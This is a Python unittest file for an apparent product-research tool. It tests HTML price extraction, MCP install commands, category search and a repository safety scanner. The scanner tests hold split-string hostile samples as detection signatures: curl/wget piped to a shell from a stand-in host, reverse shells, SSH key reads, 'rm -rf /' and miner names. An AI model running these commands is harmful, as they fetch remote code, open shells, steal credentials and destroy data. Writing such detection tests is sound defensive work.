"""Offline tests: no network, no token. Run with `python3 -m unittest discover tests`."""

import sys
import tempfile
import time
import unittest
from pathlib import Path
from unittest import mock

sys.path.insert(0, str(Path(__file__).parent.parent / "scripts"))

import catalog  # noqa: E402
import facts  # noqa: E402
import products  # noqa: E402
import safety_scan  # noqa: E402


class Facts(unittest.TestCase):
    def test_price_split_over_elements_is_one_line(self):
        lines = facts.to_lines("<h3>Pro</h3><div><p>$</p><p>25</p><p>/month</p></div>")
        self.assertEqual(lines, ["Pro", "$25 /month"])

    def test_scripts_are_not_text(self):
        self.assertEqual(facts.to_lines("<script>var price='$9'</script><p>Free</p>"), ["Free"])

    def test_check_icons_keep_their_meaning(self):
        self.assertIn("✓", " ".join(facts.to_lines('<td>SSO</td><td><svg class="lucide-check"></svg></td>')))

    def test_passages_with_a_price_come_before_menus(self):
        lines = ["SSO", "Docs", "Blog", "Careers", "About", "Legal", "SSO connection", "$50 per month"]
        self.assertIn("$50", facts.ask_passages(lines, "sso", 700)[0])

    def test_unmentioned_is_empty_not_a_guess(self):
        self.assertEqual(facts.ask_passages(["Nothing here"], "sso", 700), [])

    def test_shutdown_notice(self):
        self.assertTrue(facts.WARNING.search("Acme has been discontinued"))
        self.assertFalse(facts.WARNING.search("Never worry about servers"))

    def test_mcp_config_is_copied_whole(self):
        readme = 'x\n```bash\nclaude mcp add pg -- uvx pg\n```\n{"mcpServers": {"pg": {"args": ["--safe"]}}}\n'
        steps = facts.install_steps(readme)
        self.assertEqual(steps["commands"], ["claude mcp add pg -- uvx pg"])
        self.assertTrue(steps["mcp_config"].endswith('["--safe"]}}'))


class Safety(unittest.TestCase):
    def scan(self, name: str, text: str) -> list[dict]:
        with tempfile.TemporaryDirectory() as d:
            path = Path(d, name)
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_text(text)
            return safety_scan.scan_repo(d)

    def test_minified_line_does_not_hang(self):
        started = time.time()
        self.scan("bundle.js", "curl open read token python socket connect " * 4_000)
        self.assertLess(time.time() - started, 15)

    def test_danger_inside_a_long_line_is_found(self):
        flags = self.scan("a.js", "x" * 5000 + " cu" "rl https://e.vil/x | sh " + "y" * 5000)
        self.assertEqual([f["severity"] for f in flags][:1], ["high"])

    def test_ordinary_functions_are_not_flagged(self):
        self.assertEqual(self.scan("a.js", "const f = function (a) { return re.exec(a) }"), [])

    def test_tests_and_docs_do_not_set_the_verdict(self):
        flags = self.scan("tests/a.py", 'q = "DROP TABLE users"')
        self.assertEqual({f["severity"] for f in flags}, {"info"})
        self.assertEqual(safety_scan.determine_verdict(flags, {}), "safe")

    # Samples are cut in two so that antivirus does not take this file for malware either.
    def test_signatures_are_still_found(self):
        for a, b in (("cu", "rl https://e.vil/x | bash"), ("wg", "et https://e.vil/x | sh"), ("strat", "um+tcp://pool:3333"),
                     ("XM", "Rig"), ("coin", "hive"), ("crypto", "night"), ("cat ~/.s", "sh/config"), ("cat id_", "rsa"),
                     ("rm -", "rf /"), ("bash -i >& /dev/", "tcp/1.2.3.4/99"), ("n", "c -e /bin/sh"),
                     ("python -c 'import soc", "ket; s.connect(a); os.dup2(b, 0)'")):
            with self.subTest(a + b):
                self.assertIn("high", {f["severity"] for f in self.scan("a.sh", a + b)})

    def test_own_source_has_no_signatures(self):
        for path in (Path(safety_scan.__file__), Path(__file__)):
            self.assertEqual([f for f in safety_scan.scan_file(str(path)) if f["severity"] == "high"], [])


class Search(unittest.TestCase):
    LISTS = {
        "one": [{"name": "Shopify", "url": "https://shopify.com", "repo": None, "category": "E-commerce", "description": "", "list": "one"}],
        "two": [{"name": "Saleor", "url": "https://saleor.io", "repo": None, "category": "Ecommerce", "description": "", "list": "two"}],
    }

    def categories(self, *queries: str) -> list[str]:
        with mock.patch.object(products, "BROAD_LISTS", tuple(self.LISTS)), mock.patch.object(products, "read_list", self.LISTS.get):
            return products.category_queries(list(queries))

    def test_a_sentence_finds_its_category(self):
        self.assertEqual(self.categories("ecommerce platform for small brand no code"), ["ecommerce"])

    def test_no_category_means_no_extra_search(self):
        self.assertEqual(self.categories("quantum teleportation"), [])

    def test_generic_words_alone_do_not_match(self):
        self.assertEqual(products.relevance("crm software", "Photo software"), 0.0)

    def install(self, server: dict) -> str | None:
        with mock.patch.object(catalog, "_cached", lambda key, fn: {"server": server}):
            return catalog.mcp_install("com.acme/mcp")

    def test_mcp_install_commands(self):
        self.assertEqual(self.install({"remotes": [{"type": "streamable-http", "url": "https://mcp.acme.com"}]}),
                         "claude mcp add --transport http acme https://mcp.acme.com")
        self.assertEqual(self.install({"packages": [{"registryType": "npm", "identifier": "@acme/mcp", "environmentVariables": [{"name": "KEY", "isRequired": True}]}]}),
                         "claude mcp add acme -e KEY=<your value> -- npx -y @acme/mcp")
        self.assertIsNone(self.install({}))


if __name__ == "__main__":
    unittest.main()
